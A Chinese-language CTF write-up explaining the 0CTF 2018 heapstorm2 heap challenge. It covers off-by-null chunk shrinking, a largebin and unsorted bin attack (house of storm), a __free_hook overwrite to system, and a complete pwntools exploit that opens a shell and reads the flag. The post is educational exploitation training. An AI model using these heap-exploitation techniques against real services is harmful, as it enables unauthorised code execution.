---
layout: post
title: "0CTF 2018 heapstorm2：house of storm 从 off-by-null 到 __free_hook"
date: 2026-12-06 12:30:00 +0800
categories: pwn
tags: [heap, house-of-storm, largebin-attack, unsorted-bin, off-by-null, glibc-2.23, 0ctf]
---

> **TL;DR**　两次 chunk shrink 造出两个「能改空闲块元数据」的错位指针 → largebin attack 在假 chunk 的 header 上错位伪造 size、并给它的 `bk` 填一个可写堆地址 → unsorted bin attack 把 unsorted 的 `bk` 引向假 chunk，`malloc` 就把 mmap 的菜单数组当 chunk 返回 → 改写数组拿到任意读写，泄 libc，打 `__free_hook = system`。
>
> **关键词**：off-by-null、chunk shrink、largebin attack、unsorted bin attack、house of storm、`__free_hook`、glibc 2.23

**读前提示**：这篇是完整复现记录，按「程序结构 → 两次 shrink → 双 bin 攻击 → 任意读写」顺序走；不想看分析的可以直接跳到第 11 节看 exp。

---

## 目录

- 0. 一句话总览
- 1. 题目信息
- 2. 程序结构
- 3. 利用总览（4 步）
- 4. 前置准备：unsorted / largebin 的“前后”到底是什么
- 5. 第一处 chunk shrink（slot1 ↔ chunk7 重叠）
- 6. 第二处 chunk shrink（slot4 ↔ chunk8 重叠）
- 7. 把 L 送进 largebin、U 留在 unsorted（⑮）
- 8. largebin attack：在假 chunk 上伪造 size 和 bk
- 9. house of storm：malloc 返回假块
- 10. 从“只能写死地址”到“任意读写”
- 11. 完整 exp（远程可直接跑，需重试）
- 12. 16 次 malloc 对照表
- 13. 踩坑与 Q&A
- 14. 速查
- 15. 参考

---

> 题型：菜单堆 / off-by-null / chunk shrink / largebin attack / unsorted bin attack（house of storm）
> 平台：BUUCTF、CTF²（远程实例已关闭）
> 本地复现：libc 2.23（目录内 `libc-2.23.so` + `ld-2.23.so`）
> 结果：远程打通，flag = `CTF2{***已脱敏***}`

---

## 0. 一句话总览

**off-by-null 把一个大 chunk 的 size 缩小 → 两次 “chunk shrink” 造出两个能改空闲块元数据的“错位指针” → largebin attack 在假 chunk 的 header 上错位伪造 size、并给它的 bk 填一个可写堆地址 → unsorted bin attack 把 unsorted 的 bk 引到假 chunk，malloc 就把假 chunk 分配出来（= mmap 的菜单数组）→ 改写数组拿到任意读，泄 libc → 打 `__free_hook = system`。**

---

## 1. 题目信息

| 项 | 内容 |
|---|---|
| 题目 | 0ctf 2018 heapstorm2 |
| 赛事 | **0CTF/TCTF 2018 Quals**（2018-03-31 ~ 04-02，699 队参赛；出题方 0ops / eee / Keenlab） |
| 赛时情况 | 有队伍解出；赛后官方解由 eee 的 Jackyxty 发布（CTFtime 标为 Official solution）。当年动态计分下这题 785 分，是 6 道 pwn 里分值最高的，属于“解出人数很少”那档 |
| 原始 flag 格式 | 当年原题 flag 是一句英文长句（内容略）；BUUCTF/CTF² 复刻换成了平台格式 |
| 附件 | `0ctf_2018_heapstorm2`（16808 字节） |
| sha256 | `a0718af4979817796187d6205de5351d55fbfd8c9d163ae878aa1c2dfca0d748` |
| 架构 | ELF64 x86-64 |
| libc | 2.23（BUUCTF 远程用 `libc-2.23.so`，泄漏偏移见下） |
| 远程 | CTF² `*.tcp-ctf2.dasctf.com:9999`（TLS；实例已失效，打的时候要 `ssl=True, sni=HOST`） |
| 难度 | 高。保护全开 + fastbin 被禁 + 需要堆合并/双 bin 配合，是当年 0ctf 的 hard 题 |

保护（用 readelf 核对，不是只看 checksec 字样）：

```
PIE         : 开（ELF 为 DYN，代码段重定位）
NX          : 开
Canary      : 开（导入 __stack_chk_fail）
RELRO       : Full RELRO（有 PT_GNU_RELRO，且 .dynamic 里 DT_BIND_NOW 存在）
```

> 注意：`checksec` 有时把 `DT_BIND_NOW` 漏判成 Partial RELRO，这题实际是 **Full RELRO**。判据：program header 有 `PT_GNU_RELRO`，且 dynamic 里有 `DT_BIND_NOW`（tag 24）。

所以不能改 GOT，最终走 `__free_hook`。

---

## 2. 程序结构

### 2.1 菜单

```
1. alloc    2. update(edit)    3. delete    4. show    5. exit
提示串："Command: " / "Index: " / "Size: " / "Content: " / "Chunk[%d]: "
```

关键函数地址（IDA 反编译用）：

| 函数 | 地址 | 说明 |
|---|---|---|
| main | 0x12E2 | 菜单循环 |
| add | 0xDE6 | calloc 分配，自动找空槽 |
| update | 0xF21 | 读内容 + `strcpy(ptr+len, "HEAPSTORM_II")` ← 漏洞 |
| delete | 0x109B | free + 清空槽 |
| show | 0x11B5 | 校验权限后按保存的 size 打印 |
| readint | 0x1551 | atol 读整数 |
| xor_ptr | 0xBB0 | `值 ^ *(arr+0)` |
| xor_size | 0xBCC | `值 ^ *(arr+8)` |

### 2.2 初始化（很关键）

程序启动时：

1. `setvbuf(stdin/stdout, ...)`；
2. **禁用 fastbin**：`mallopt(M_MXFAST, 0)`（等价于 `global_max_fast = 0`）。
   → 0x20 这类小块 free 之后**不会进 fastbin**，而是进 unsorted/smallbin，才能参与后面的合并。**这是整题能成立的前提之一。**
3. `mmap(0x13370000, 0x1000, ...)` 一块**固定地址**内存（不受 PIE 影响），数组放在 **`0x13370000 + 0x800 = 0x13370800`**；
4. 读/生成 0x18 字节随机数作为 XOR key，把指针和 size 混淆着存。

### 2.3 数组布局（`heap_arr`，基址 0x13370800）

```
0x13370800  key_ptr        ← 存 ptr 时 XOR 的 key
0x13370808  key_size       ← 存 size 时 XOR 的 key
0x13370810  perm1          ┐ show 校验：perm1 ^ perm2 == 0x13377331
0x13370818  perm2          ┘
0x13370820  chunks[0].ptr
0x13370828  chunks[0].size
0x13370830  chunks[1].ptr
0x13370838  chunks[1].size
0x13370840  chunks[2].ptr
0x13370848  chunks[2].size
...（共 16 组，最后 chunks[15] 在 0x13370910 / 0x13370918）
```

解码方式：

```c
真实 ptr  = chunks[i].ptr  ^ key_ptr;     // xor_ptr(arr, stored)
真实 size = chunks[i].size ^ key_size;    // xor_size(arr, stored)
```

**所以把 key_ptr / key_size 清零后，存进去的就是裸地址。**

### 2.4 add（0xDE6）

```c
for (i = 0; i <= 15; ++i) {
    if (解码后的 chunks[i].size == 0) {        // 第一个空槽
        read Size; if (12 < size && size <= 4096) {
            v = calloc(size, 1);                // ← 是 calloc，会清零
            chunks[i].size = size ^ key_size;
            chunks[i].ptr  = v    ^ key_ptr;
            puts("Chunk %d Allocated");
        } else puts("Invalid Size");
        return;
    }
}
```

- 分配**不接受 index**，自动找第一个空槽；
- 用 `calloc`（堆内容初始为 0，这点对后面 fake prev_size 的布置有用）；
- size 范围 `(12, 4096]`。

### 2.5 update（0xF21）—— 漏洞点

```c
read Index; if (index >= 16) return;
if (解码后的 size == 0) { "Invalid Index" }
read Size (v20); if (v20 <= 0) return;
if (v20 > 解码后的 size - 12) { "Invalid Size" }      // 只允许写到 size-12
read(ptr, v20);                                        // 读 v20 字节
strcpy(ptr + v20, "HEAPSTORM_II");                     // ← 固定写 13 字节！
```

`"HEAPSTORM_II"` 是 12 字节，加上结尾 `\0` 一共 **13 字节**。当 `v20 == size-12` 时，最后那个 `\0` 正好写进**下一个 chunk 的 size 最低字节** → **off-by-null（1 字节）**。

### 2.6 show（0x11B5）

```c
if ( (perm1 ^ perm2) != 0x13377331 ) return puts("Permission denied");   // 0x13377331 = 322401073
read Index; if (index>=16) ...
if (解码后 size == 0) "Invalid Index"
printf("Chunk[%d]: ", index);
print(ptr, 解码后 size);        // 按 size 打印
puts("");
```

- 只有 show 校验权限魔数 `0x13377331`，add/update/delete 都不校验；
- 打印长度用的是数组里保存的 size，所以**改数组里的 size 就能控制打印长度**（后面拿它做任意读）。

### 2.7 delete（0x109B）

free 掉 ptr，然后把数组里对应一项清零（size 清零后即可被 add 重新使用）。

---

## 3. 利用总览（4 步）

```
① chunk shrink（两次）        → 拿到两个“能改空闲块元数据”的错位指针：
                                 slot7 能改 unsorted 里的 U
                                 slot8 能改 largebin 里的 L
② largebin attack            → 在假 chunk（0x133707e0）上：
                                 错位写 size = 0x56（chunksize 0x50 + 两个标志位）
                                 写 bk = 一个可写堆地址（victim）
③ unsorted bin attack        → U.bk = fake_chunk，让 unsorted 链走到假块
   + malloc(0x48)               malloc 发现假块 size == 请求 → 返回假块
                                假块 user = 0x133707f0 = 数组 - 0x10
④ 改数组 / 任意读写           → key 清零、perm 恢复，chunks[0].ptr = 数组自己
                                 edit(0) 重写数组 → chunks[1] 指向任意地址 → 任意读
                                 泄 heap → 泄 libc → __free_hook = system → free("/bin/sh")
```

---

## 4. 前置准备：unsorted / largebin 的“前后”到底是什么

很多人卡在这里，先明确：

- 每个 bin 是**以 `main_arena.bins[N]` 为环心的循环双向链表**；
- 空闲 chunk 在链表里用 chunk 头部的 **`fd`（+0x10）**、**`bk`（+0x18）** 互指；
- **bin 里只有一块时，它的 `fd = bk = bin 头`**（不是没有“前后”，而是前后都指向 bin 头）；
- **largebin 额外**用 **`fd_nextsize`（+0x20）/ `bk_nextsize`（+0x28）** 维护一条“按大小排序”的链，只有当一块 largebin 里有多块时才真正生效；
- “同一片内存既像 unsorted 又像 largebin”不成立：**在哪个 bin 就用哪个 bin 的字段语义**，换 bin 时 glibc 会重写 fd/bk。你看到的“混”是**不同菜单槽位的指针互相重叠/错位**造成的，不是一块 chunk 同时属于两个 bin。

> 另外，一个**空闲 chunk 的全部元数据只有 4 个 qword**：`prev_size / size / fd / bk`；largebin 才多 `fd_nextsize / bk_nextsize`。这决定了后面 `edit(7)` 写 4 个字段、`edit(8)` 写 6 个字段。

---

## 5. 第一处 chunk shrink（slot1 ↔ chunk7 重叠）

### 5.1 铺堆

```python
alloc(0x18)    # ① slot0  A0
alloc(0x508)   # ② slot1  chunk1（回头要被缩小的大块）
alloc(0x18)    # ③ slot2  chunk2
alloc(0x18)    # ④ slot3  A3（占位，防止合并到不该去的地方）
alloc(0x508)   # ⑤ slot4  chunk4（第二次 shrink 用）
alloc(0x18)    # ⑥ slot5  chunk5
alloc(0x18)    # ⑦ slot6  A6
```

chunk 换算：`0x18 → 0x20`、`0x508 → 0x510`、`0x4d8 → 0x4e0`、`0x4e8 → 0x4f0`、`0x38 → 0x40`、`0x48 → 0x50`。

设 chunk1 的 chunk 地址为 `H1`：

```
A0(0x20)@H1-0x20 | chunk1(0x510)@H1 | chunk2(0x20)@H1+0x510 | A3(0x20)@H1+0x530 |
chunk4(0x510)@H1+0x550 | chunk5(0x20)@H1+0xa60 | A6(0x20)@H1+0xa80 | top
```

### 5.2 两次写 + 一次 free = 把 0x510 变 0x500

```python
edit(1, b'a' * 0x4f0 + p64(0x500))   # 在 chunk1 用户区尾部（H1+0x500）埋一个假 prev_size = 0x500
delete(1)                            # chunk1 进 unsorted；同时 chunk2 的 PREV_INUSE 被清 0
edit(0, b'a' * 0xc)                  # off-by-null：chunk1 的 size 0x511 -> 0x500
```

- `edit(0, 'a'*0xc)`：A0 的 size 是 0x18，`0xc = 0x18 - 12`，`strcpy` 的 `\0` 正好落在 `H1+0x8` = chunk1 的 size 最低字节，`0x11 → 0x00`；
- 于是分配器认为 chunk1 只有 **0x500**，比真实少了 0x10。

### 5.3 从这块 0x500 里切两块

```python
alloc(0x18)   # ⑧ slot1：0x20 @ H1
alloc(0x4d8)  # ⑨ slot7：0x4e0 @ H1+0x20   ← chunk7
```

`0x20 + 0x4e0 = 0x500`，正好吃满。此时：

```
chunk7 的 chunk 头 = H1+0x20，chunk7 的 user = H1+0x30
slot1 的 chunk     = H1（0x20），user = H1+0x10 ~ H1+0x40
```

注意 `slot1 的 user` 盖住了 chunk7 的 `prev_size(H1+0x20) / size(H1+0x28) / fd(H1+0x30) / bk(H1+0x38)`。

### 5.4 关键合并：free(1) + free(2) → 0x530 空闲块把 chunk7 包进去

```python
delete(1)   # 放掉 0x20 的 head
delete(2)   # 放掉 chunk2（@H1+0x510）
```

- `chunk2` 的 `PREV_INUSE` 位在第一次 `free(chunk1)` 时就被清成了 0；
- 所以 `free(chunk2)` 会**向前合并**，按它残留的边界把 chunk1 那块区域整个吞回来：`0x510 + 0x20 = 0x530`，合并块从 `H1` 横跨到 `H1+0x530`；
- 而 chunk7（还在 slot7 里、allocated）落在 `H1+0x20 ~ H1+0x500` —— **被包在这个空闲块内部 → overlap 成立**。

> glibc 2.23 的 free 在这个合并里**不做 `chunksize(p) == prev_size` 一致性校验**（这个检查是 2.29 才补上的），所以“回到旧边界”的合并能成立。这里的具体 prev_size 记账不用背，记住结果：**合并出 0x530 的空闲块，chunk7 被包住**。

### 5.5 重新切出来，拿到两个“错位指针”

```python
alloc(0x38)   # ⑩ slot1：0x40 @ H1
alloc(0x4e8)  # ⑪ slot2：0x4f0 @ H1+0x40   ← 记作 U
```

`0x40 + 0x4f0 = 0x530`，正好切完。此时：

```
chunk7.user = H1+0x30
U.chunk     = H1+0x40        （slot2 指向它）
→ chunk7.user = U.chunk - 0x10
```

**这就是 `edit(7, ...)` 能改到 U 的 chunk 头（prev_size/size/fd/bk）的原因。** 而 U 现在是一个 allocated 的 0x4f0 块，后面会被 free 进 unsorted。

---

## 6. 第二处 chunk shrink（slot4 ↔ chunk8 重叠）

对 chunk4 重做一遍（`H2 = chunk4 = H1+0x550`）：

```python
delete(4)                  # chunk4 进 unsorted，清 chunk5 的 PREV_INUSE
edit(3, b'a' * 0xc)        # off-by-null：chunk4 的 0x511 -> 0x500
alloc(0x18)                # ⑫ slot4：0x20 @ H2
alloc(0x4d8)               # ⑬ slot8：0x4e0 @ H2+0x20   ← chunk8
delete(4)                  # 放掉 0x20 头
delete(5)                  # 合并成 0x530 @ H2（把 chunk8 包住）
alloc(0x48)                # ⑭ slot4：0x50 @ H2
```

**和第一次不同的地方**：这次合并出的 0x530 只被切走 **0x50**，剩下 **0x4e0** 留在 unsorted —— 这块就是后面的 **L**。

```
chunk8.chunk = H2+0x20，chunk8.user = H2+0x30
L.chunk      = H2+0x50（unsorted 里的 0x4e0 空闲块）
→ chunk8.user = L.chunk - 0x20
```

**这就是 `edit(8, ...)` 能改到 L 的头（prev_size/size/fd/bk/fd_nextsize/bk_nextsize）的原因。**

### 6.1 为什么第二次是 0x48 而不是 0x38

两个数值都是反推出来的：

- **第一次（0x38）**：要让 `U.chunk = chunk7.user + 0x10`。合并块 0x530 从 `H1` 开始，chunk7.user 固定是 `H1+0x30`，所以第一块必须是 `0x40`（= request 0x38），剩下的 `0x530-0x40 = 0x4f0` 就是 U（= request 0x4e8）。**0x530 被吃干净，unsorted 空**。
- **第二次（0x48）**：要让 `L.chunk = chunk8.user + 0x20`。chunk8.user 是 `H2+0x30`，所以那个“被切走的活块”必须是 `0x50`（= request 0x48），剩下的 `0x530-0x50 = 0x4e0` 才是 L。
  如果这里也写 0x38：剩下的是 0x4f0，**和 U 一样大**；U 插进 largebin 时会命中“等大”分支 `if (size == fwd->size) fwd = fwd->fd;`，**跳过 fd_nextsize 维护，错位写不会发生，house of storm 直接失败**。

所以 0x4e0 是刻意选的：**和 U(0x4f0) 同 bin（0x4c0~0x4ff 归同一个 largebin）、不同大小**，插入时才会走 else 分支触发 `victim->bk_nextsize->fd_nextsize = victim`。

---

## 7. 把 L 送进 largebin、U 留在 unsorted（⑮）

```python
delete(2)          # U(0x4f0) 进 unsorted；此时 unsorted 里已有更老的 L(0x4e0)
alloc(0x4e8)       # ⑮ 扫描 unsorted：先遇到 L → 太小放不进，丢进 largebin
                   #                  再遇到 U → 正好等大，原样要回给 slot2
delete(2)          # U 再进 unsorted，等 ⑯ 触发
```

unsorted 是**头插、从尾部（最老的）开始扫**（`victim = unsorted_chunks(av)->bk`），所以 ⑮ 先处理 L。

> 顺带回答一个常见疑问：**⑭ 之后 unsorted 里的 0x4e0 哪来的？** 不是 shrink 剩下的，是 ⑭ 这次 malloc **切剩下的 remainder**：合并块 0x530 只被切走 0x50，剩余 0x4e0 被 glibc 挂回 unsorted（`_int_malloc` 里 `unsorted_chunks(av)->bk = unsorted_chunks(av)->fd = remainder;`）。⑬ 之后 unsorted 确实空，但 `delete(4); delete(5)` 又合并出了新的 0x530。

终局：

| 块 | 在哪个 bin | 大小 | 谁改它 | 改的入口 |
|---|---|---|---|---|
| **U** | unsorted | 0x4f0 | `edit(7)` | chunk7.user = U − 0x10 |
| **L** | largebin | 0x4e0 | `edit(8)` | chunk8.user = L − 0x20 |

---

## 8. largebin attack：在假 chunk 上伪造 size 和 bk

目标假块：

```python
heaparray  = 0x13370800        # 数组基址（= 0x13370000 + 0x800）
fake_chunk = heaparray - 0x20  # = 0x133707e0，伪造的 chunk 头
                               # malloc 成功后 user = 0x133707f0 = 数组 - 0x10
```

### 8.1 edit(8)：改 L（largebin 块）

```python
payload  = b'a' * 0x20 + p64(0) + p64(0x4e1) + p64(0) + p64(fake_chunk + 8)
payload += p64(0) + p64(fake_chunk - 0x18 - 5)
edit(8, payload)
```

落点（chunk8.user = L − 0x20）：

| 偏移 | 字段 | 值 |
|---|---|---|
| +0x20 | L.prev_size | 0 |
| +0x28 | L.size | 0x4e1 |
| +0x30 | L.fd | 0 |
| +0x38 | **L.bk** | `fake_chunk + 8` = 0x133707e8 |
| +0x40 | L.fd_nextsize | 0 |
| +0x48 | **L.bk_nextsize** | `fake_chunk - 0x18 - 5` = 0x133707c3 |

### 8.2 插入 U 时 glibc 干的两处写

⑯ 的 `malloc(0x48)`（nb = 0x50）处理 unsorted 时，U(0x4f0) 放不进去，被插进 largebin。largebin 里已有 L，插入代码执行：

```c
victim->bk_nextsize = fwd->bk_nextsize;          // = 0x133707c3
victim->bk_nextsize->fd_nextsize = victim;       // ★写 1：落到 0x133707c3 + 0x20 = 0x133707e3
...
bck = fwd->bk;                                   // = 0x133707e8
...
bck->fd = victim;                                // ★写 2：落到 0x133707e8 + 0x10 = 0x133707f8
```

两处写进去的值都是 **victim（堆地址，形如 `0x0000_56xx_xxxx_xxxx`）**，但落点不同：

| 写 | 表达式 | 表达式里字段偏移 | 落点 | 效果 |
|---|---|---|---|---|
| 写 1 | `X->fd_nextsize = victim` | fd_nextsize 在 +0x20 | `fake_chunk + 3`（错位 3 字节） | 指针第 6 字节 `0x56` 正好落在 **`fake_chunk.size`（+0x8）**，得到 `size = 0x56` → chunksize `0x50`，且带 `IS_MMAPPED(0x2)` / `NON_MAIN_ARENA(0x4)` |
| 写 2 | `X->fd = victim` | fd 在 +0x10 | `fake_chunk + 0x18` | 假块的 **bk = victim**（一个可写的堆块），满足 unsorted 那一步对 bk 的要求 |

**参数换算公式**：

```
想写到地址 A 的 fd 字段         → X = A - 0x10
想写到地址 A 的 fd_nextsize 字段 → X = A - 0x20
```

- 写 size：`A = fake_chunk + 3` → `bk_nextsize = fake_chunk + 3 - 0x20 = fake_chunk - 0x18 - 5`；
- 写 bk：`A = fake_chunk + 0x18` → `bk = fake_chunk + 0x18 - 0x10 = fake_chunk + 8`。

**为什么 size 要错位 3 字节？** 因为要的是“让堆地址的**第 6 个字节**（0x55/0x56）落到 size 的最低字节”。写 1 从 `fake_chunk+3` 开始写 8 字节，`size` 在 `fake_chunk+8`，偏移差 5 → 正好是堆地址的第 6 字节（0-based index 5）。

### 8.3 edit(7)：改 U（unsorted 块）

```python
edit(7, b'a' * 0x10 + p64(0) + p64(0x4f1) + p64(0) + p64(fake_chunk))
```

落点（chunk7.user = U − 0x10）：

| 偏移 | 字段 | 值 | 说明 |
|---|---|---|---|
| +0x10 | U.prev_size | 0 | 占位 |
| +0x18 | U.size | 0x4f1 | 必须合法，否则 unsorted 遍历时 size 检查会挂 |
| +0x20 | U.fd | 0 | unsorted 处理**不读 fd**，随便 |
| +0x28 | **U.bk** | `fake_chunk` | ★唯一真正要打的：把 unsorted 链的下一块引到假块 |

> 为什么只写 4 个字段：**空闲 chunk 元数据就 4 个 qword**；`fd_nextsize/bk_nextsize` 是 largebin 专用，U 在 unsorted 时 glibc 不看，等 U 被插进 largebin 时 glibc 会**从 L 读、往 U 写**，不需要我们预先填。

---

## 9. house of storm：malloc 返回假块

`alloc(0x48)`（⑯，nb = 0x50）的内部顺序：

1. fastbin：被禁用，跳过；
2. smallbin：空；
3. **unsorted**：取到 U(0x4f0)，比 0x50 大、不精确匹配 → 按规则放进 **largebin**
   → 触发上面两处 largebin 写，把假块的 `size = 0x56`、`bk = victim` 布置好；
4. unsorted 继续取下一块：`unsorted->bk` 已被改成 **假块 0x133707e0**
   → `chunksize = 0x56 & ~7 = 0x50`，**正好等于请求大小 0x50 → 精确命中**；
5. 返回假块 user = **0x133707f0**。

于是 `slot2` 现在指向 `0x133707f0`，也就是数组前面 0x10 个字节。

### 9.1 为什么有概率失败（约一半）

`size` 的字节来自**堆地址的第 6 字节**：

- 堆地址是 `0x55xx_xxxx_xxxx` → size = `0x55`：`IS_MMAPPED(0x2)` 位为 0，malloc 返回前的断言 `assert(!mem || chunk_is_mmapped(...) || av == arena_for_chunk(...))` 过不了 → 崩；
- 堆地址是 `0x56xx_xxxx_xxxx` → size = `0x56`：`IS_MMAPPED`、`NON_MAIN_ARENA` 都亮 → 断言短路通过 → 成功。

ASLR 下堆地址第 6 字节随机是 0x55/0x56，所以**同一份 exp 要跑多次**。实战做法：把整个利用包进 `for attempt in range(30)` 循环重试。

---

## 10. 从“只能写死地址”到“任意读写”

现在唯一的写入口是 `edit(2)`：固定写 `0x133707f0`，长度受数组里 slot2 的 size 限制。数组在它 +0x10 处。

### 10.1 一发 edit(2)：覆盖数组头

```python
edit(2, p64(0) * 5 + p64(0x13377331) + p64(heaparray))
```

| 地址 | 字段 | 值 |
|---|---|---|
| 0x133707f0 | 假块 fd | 0（填充） |
| 0x133707f8 | 假块 bk | 0（填充） |
| 0x13370800 | key_ptr | 0 → 之后存裸地址 |
| 0x13370808 | key_size | 0 |
| 0x13370810 | perm1 | 0 |
| 0x13370818 | perm2 | **0x13377331** → 过 show 校验 |
| 0x13370820 | **chunks[0].ptr** | **heaparray** → slot0 指向数组自己 |

前两个 qword 只是**填 0x10 的缝**（假块 user 到数组头）。

### 10.2 edit(0)：重写数组（自锁）

slot0 指向数组后，`edit(0, ...)` 就是“重写整个菜单数组”。每次 payload 都要：

- `key_ptr/key_size = 0`（裸地址）；
- `perm1 ^ perm2 = 0x13377331`（show 要用）；
- `chunks[0] = (heaparray, 0x1000)`（**把 slot0 再指回数组，保持这个写能力**，并放大 size）。

### 10.3 三次 edit(0)

```python
# 1) 泄 heap：读 largebin 写进 fake_chunk+3 的那个堆地址
payload = p64(0)*3 + p64(0x13377331) + p64(heaparray) + p64(0x1000)
payload += p64(0x133707e3) + p64(8)      # chunks[1] = (0x133707e3, 8)
edit(0, payload); show(1) → chunk = u64(recv(8))

# 2) 泄 libc：读 victim 的 fd → main_arena 里的地址
payload = p64(0)*3 + p64(0x13377331) + p64(heaparray) + p64(0x1000)
payload += p64(chunk + 0x10) + p64(8)
edit(0, payload); show(1) → libc_base = u64(recv(8)) - 0x3c4b78

# 3) 打 free_hook
free_hook = libc_base + 0x3c67a8
system    = libc_base + 0x45390
payload  = p64(0)*4 + p64(heaparray) + p64(0x1000) + p64(free_hook) + p64(8 + 12)
payload += p64(heaparray + 0x48) + b'/bin/sh\x00'
edit(0, payload)
edit(1, p64(system))      # 写 __free_hook
delete(2)                 # free(0x13370848) → system("/bin/sh")
```

- 第 2 次的 `chunk` 是第 1 次读到的堆地址（victim 块），`chunk+0x10` 是它的 fd；
- 2.23 的泄漏偏移：`libc_base = leak - 0x3c4b78`（= `__malloc_hook + 0x68`）；
- 第 3 次把 `/bin/sh` 放在 `0x13370848`（数组里 chunks[2].ptr 那块位置），`chunks[2].ptr = 0x13370848`，`delete(2)` 就是对它 `free()` → 命中 `__free_hook` → `system("/bin/sh")`；
- 注意第 3 次 `p64(0)*4` 让 perm 变成 0（不满足校验），但**后面不再调 show**，不影响 `delete`。

---

## 11. 完整 exp（远程可直接跑，需重试）

```python
from pwn import *

context(arch='amd64', os='linux', log_level='info')

HOST = 'your-instance.tcp-ctf2.dasctf.com'   # 换成你自己的实例
PORT = 9999
FREE_HOOK = 0x3c67a8
SYSTEM    = 0x45390
LEAK_OFF  = 0x3c4b78


def alloc(size):
    p.sendlineafter(b'Command: ', b'1')
    p.sendlineafter(b'Size: ', str(size).encode())


def edit(index, content):
    p.sendlineafter(b'Command: ', b'2')
    p.sendlineafter(b'Index: ', str(index).encode())
    p.sendlineafter(b'Size: ', str(len(content)).encode())
    p.sendafter(b'Content: ', content)


def delete(index):
    p.sendlineafter(b'Command: ', b'3')
    p.sendlineafter(b'Index: ', str(index).encode())


def show(index):
    p.sendlineafter(b'Command: ', b'4')
    p.sendlineafter(b'Index: ', str(index).encode())


def run():
    global p
    p = remote(HOST, PORT, ssl=True, sni=HOST)

    # ---- 第一次 chunk shrink：slot1 与 slot7 重叠 ----
    alloc(0x18); alloc(0x508); alloc(0x18)
    edit(1, b'a' * 0x4f0 + p64(0x500))
    alloc(0x18); alloc(0x508); alloc(0x18)
    edit(4, b'a' * 0x4f0 + p64(0x500))
    alloc(0x18)
    delete(1)
    edit(0, b'a' * 0xc)                  # off-by-null：0x511 -> 0x500
    alloc(0x18); alloc(0x4d8)
    delete(1); delete(2)
    alloc(0x38); alloc(0x4e8)            # slot1 重叠 chunk7（U = slot2 的 0x4f0）

    # ---- 第二次 chunk shrink：slot4 与 slot8 重叠，并留下 unsorted 的 L ----
    delete(4)
    edit(3, b'a' * 0xc)
    alloc(0x18); alloc(0x4d8)
    delete(4); delete(5)
    alloc(0x48)                          # slot4 重叠 chunk8；剩余 0x4e0 = L

    # ---- 把 L 挤进 largebin，U 留在 unsorted ----
    delete(2)
    alloc(0x4e8)
    delete(2)

    # ---- largebin attack 打扮假块 ----
    heaparray = 0x13370800
    fake_chunk = heaparray - 0x20
    edit(7, b'a' * 0x10 + p64(0) + p64(0x4f1) + p64(0) + p64(fake_chunk))
    payload  = b'a' * 0x20 + p64(0) + p64(0x4e1) + p64(0) + p64(fake_chunk + 8)
    payload += p64(0) + p64(fake_chunk - 0x18 - 5)
    edit(8, payload)

    # ---- house of storm：malloc(0x48) 返回假块 ----
    alloc(0x48)
    edit(2, p64(0) * 5 + p64(0x13377331) + p64(heaparray))

    # ---- 泄 heap ----
    payload = p64(0) * 3 + p64(0x13377331) + p64(heaparray) + p64(0x1000)
    payload += p64(heaparray - 0x20 + 3) + p64(8)
    edit(0, payload)
    show(1)
    p.recvuntil(b']: ')
    chunk = u64(p.recv(8))

    # ---- 泄 libc ----
    payload = p64(0) * 3 + p64(0x13377331) + p64(heaparray) + p64(0x1000)
    payload += p64(chunk + 0x10) + p64(8)
    edit(0, payload)
    show(1)
    p.recvuntil(b']: ')
    libc_base = u64(p.recv(8)) - LEAK_OFF

    # ---- __free_hook = system ----
    free_hook = libc_base + FREE_HOOK
    system    = libc_base + SYSTEM
    payload  = p64(0) * 4 + p64(heaparray) + p64(0x1000) + p64(free_hook) + p64(8 + 12)
    payload += p64(heaparray + 0x48) + b'/bin/sh\x00'
    edit(0, payload)
    edit(1, p64(system))
    delete(2)                            # system('/bin/sh')

    p.sendline(b'id; cat /flag*; echo __END__')
    out = p.recvuntil(b'__END__', timeout=5)
    p.close()
    return out


if __name__ == '__main__':
    for attempt in range(30):
        try:
            out = run()
            print(out.decode('utf-8', 'replace'))
            if b'CTF2{' in out or b'flag{' in out:
                log.success('attempt %d SUCCESS' % attempt)
                break
            log.warning('attempt %d no flag, retry' % attempt)
        except Exception as e:
            log.warning('attempt %d failed: %r' % (attempt, e))

    # ── 小抄：中文提示必须 .encode() ──────────────────────────────
    # b'请选择操作：'         ❌ SyntaxError：bytes 字面量只允许 ASCII
    # '请选择操作：'.encode()  ✅ 先 str 再编码成 bytes（默认 utf-8）
```

---

## 12. 16 次 malloc 对照表

| 编号 | 大小 | 落点 | 作用 |
|---|---|---|---|
| ①–③ | 0x18 / 0x508 / 0x18 | slot0/1/2 | 第一组 小-大-小 |
| ④–⑥ | 0x18 / 0x508 / 0x18 | slot3/4/5 | 第二组 |
| ⑦ | 0x18 | slot6 | 占位 |
| ⑧ | 0x18 | slot1 | 切 chunk1 的 0x20 头 |
| ⑨ | 0x4d8 | slot7 | 切 chunk1 的 0x4e0 余块 = chunk7 |
| ⑩ | 0x38 | slot1 | 0x40，重叠 chunk7 头 |
| ⑪ | 0x4e8 | slot2 | 0x4f0 = **U**（后进 unsorted） |
| ⑫ | 0x18 | slot4 | 切 chunk4 的 0x20 头 |
| ⑬ | 0x4d8 | slot8 | 切 chunk4 的 0x4e0 余块 = chunk8 |
| ⑭ | 0x48 | slot4 | 0x50，重叠 chunk8；剩 0x4e0 = **L**（unsorted） |
| ⑮ | 0x4e8 | slot2 | 把 L 挤进 largebin，U 要回 |
| ⑯ | 0x48 | slot2 | house of storm，返回假块（数组前 0x10） |

---

## 13. 踩坑与 Q&A

1. **第一次在 Kali 上跑报 EOFError，不是 exp 写错。** house of storm 需要堆地址第 6 字节是 `0x56`，约一半概率失败 → 必须重试。
2. **`edit(7)` 改的是 unsorted 的 U，不是 largebin 的 L。** U 是 slot2 指向的 0x4f0 块（chunk7.user = U−0x10）；L 由 `edit(8)` 改（chunk8.user = L−0x20）。两个不同空闲块。
3. **largebin 里只有一块时也有“前后”**：fd/bk 指向 bin 头（在 `main_arena` 里），不是没有；fd_nextsize/bk_nextsize 只在多块时真正生效，本题正是利用“插入第二块时 glibc 会读 `fwd->bk_nextsize`”这一点。
4. **slot1（0x40）只能改到 chunk7 的 header + fd/bk，够不到 bk_nextsize**（它位于 chunk7+0x28，正好在 slot1 用户区之外）。
5. **数组的 `0x13377331` 是 show 的权限魔数**（`perm1 ^ perm2`），不是地址；只有 show 校验，add/update/delete 不校验。
